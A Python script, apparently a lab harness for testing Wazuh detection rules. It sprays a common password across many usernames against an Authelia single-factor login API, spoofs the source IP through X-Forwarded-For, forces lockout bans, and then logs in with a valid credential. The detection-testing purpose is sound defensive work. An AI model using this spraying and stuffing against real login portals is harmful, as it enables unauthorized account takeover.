#!/usr/bin/env python3
"""Password-spray / credential-stuffing harness against the Authelia 1FA portal.

Advanced technique demonstrated: against an SSO portal whose access policy is
`one_factor`, a single valid password (no MFA) is enough to land on a protected app.
An attacker sprays one common password across many directory users from one source;
most fail (and trip Authelia's per-user regulation ban), but a hit on any user is a
real session. This harness drives that so the Wazuh correlation can be proven.

Scenarios (all tag the attacker source via X-Forwarded-For so same_srcip holds):
  attempt <ip> <user> <pw>   one raw attempt
  spray   <ip>               spray SPRAY_PW across SPRAY_USERS (trips the ban)
  stuffing<ip>               spray, then one VALID login (user VALID_USER) from same ip
  benign  <ip>               one VALID login only, no preceding failures

The valid password is read from env AUTHELIA_VALID_PW (never hard-coded), so this file
is safe to publish. VALID_USER defaults to 'alice'.
"""
import json, os, random, string, sys, time, urllib.request, urllib.error

BASE = os.environ.get("AUTHELIA_URL", "http://127.0.0.1:18095")
VALID_USER = os.environ.get("AUTHELIA_VALID_USER", "alice")
VALID_PW = os.environ.get("AUTHELIA_VALID_PW", "")
SPRAY_PW = os.environ.get("AUTHELIA_SPRAY_PW", "Spray-Winter-2026!")
SPRAY_USERS = os.environ.get("AUTHELIA_SPRAY_USERS", "bob,carol,dave,eve,frank").split(",")
FWD_HOST = os.environ.get("AUTHELIA_FWD_HOST", "auth.example.lab")  # must match Authelia's cookie domain

HDRS_BASE = {
    "Content-Type": "application/json",
    "X-Forwarded-Proto": "https",
    "X-Forwarded-Host": FWD_HOST,
    "X-Forwarded-URI": "/",
}


def attempt(ip, user, pw):
    body = json.dumps({"username": user, "password": pw,
                       "keepMeLoggedIn": False,
                       "targetURL": f"https://{FWD_HOST}/"}).encode()
    h = dict(HDRS_BASE); h["X-Forwarded-For"] = ip
    req = urllib.request.Request(BASE + "/api/firstfactor", data=body, headers=h, method="POST")
    try:
        r = urllib.request.urlopen(req, timeout=8)
        code, payload = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        code, payload = e.code, e.read().decode()
    except Exception as e:
        code, payload = 0, str(e)
    ok = code == 200 and '"OK"' in payload
    print(f"  {user:8} from {ip:14} -> http={code} {'SUCCESS' if ok else 'fail'}")
    return ok


def do_spray(ip, n=12):
    # Spray UNIQUE (synthetic) usernames per run. A real spray hits many accounts once
    # each; using a fresh token per run also guarantees each attempt is a first-seen
    # failure (auth_fail), not a regulation ban left over from a previous run -- a ban
    # replaces the fail event and would starve the fail-frequency correlation. The volume
    # also keeps well above the rule threshold even if the UDP feed drops a datagram.
    tok = "".join(random.choices(string.ascii_lowercase, k=5))
    print(f"[spray] {SPRAY_PW!r} across {n} accounts (tag {tok}) from {ip}")
    for i in range(n):
        attempt(ip, f"{SPRAY_USERS[i % len(SPRAY_USERS)].strip()}.{tok}{i}", SPRAY_PW)
        time.sleep(0.15)
    # hammer one fresh account past the per-user retry limit to force a regulation ban
    victim = f"victim.{tok}"
    for _ in range(4):
        attempt(ip, victim, SPRAY_PW)
        time.sleep(0.15)
    print(f"[spray] done ({n + 4} attempts)")


def do_login(ip):
    if not VALID_PW:
        print("ERROR: AUTHELIA_VALID_PW not set"); sys.exit(2)
    print(f"[login] valid credential for {VALID_USER} from {ip}")
    return attempt(ip, VALID_USER, VALID_PW)


def main():
    if len(sys.argv) < 3:
        print(__doc__); sys.exit(2)
    cmd, ip = sys.argv[1], sys.argv[2]
    if cmd == "attempt":
        attempt(ip, sys.argv[3], sys.argv[4])
    elif cmd == "spray":
        do_spray(ip)
    elif cmd == "stuffing":
        do_spray(ip); time.sleep(0.5)
        ok = do_login(ip)
        print("STUFFING_SUCCESS" if ok else "STUFFING_FAILED_LOGIN")
    elif cmd == "benign":
        ok = do_login(ip)
        print("BENIGN_LOGIN_OK" if ok else "BENIGN_LOGIN_FAILED")
    else:
        print(__doc__); sys.exit(2)


if __name__ == "__main__":
    main()
